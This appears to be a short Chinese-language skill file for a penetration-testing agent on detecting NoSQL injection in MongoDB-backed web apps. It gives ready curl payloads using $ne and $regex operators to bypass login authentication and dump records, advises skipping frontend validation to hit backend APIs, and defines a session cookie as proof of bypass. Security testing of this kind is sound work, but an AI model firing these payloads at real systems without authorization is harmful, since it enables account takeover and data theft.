---
name: nosqli
description: "MongoDB / JSON NoSQL 注入检测"
---

# NoSQL 注入检测 (MongoDB)

- **先看 `Content-Type` 选载荷**：JSON 体测运算符对象（`$ne`/`$gt`/`$regex`）；表单/Query 测 `param[$ne]=` 括号写法；**先取错误口令基线**。
- **绕开前端校验直接打 API**：前端 Zod/Joi 挡对象时直接测后端原始端点；严禁 `$where` 死循环与 `$set`/`$unset` 写操作。

```bash
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/api/login" -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":""},"password":{"$ne":""}}' | head -10
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/login" \
  --data-urlencode 'username[$regex]=^admin' --data-urlencode 'password[$ne]=x' | head -10
curl -s -m 8 "http://<HOST>:<PORT>/api/items?category[\$ne]=Gifts" | head -c 400
```
- **判据**：返回 `200` + 会话 Cookie（认证绕过），或返回明显多于基线的全量记录且换值可复现（单次报错不算）。

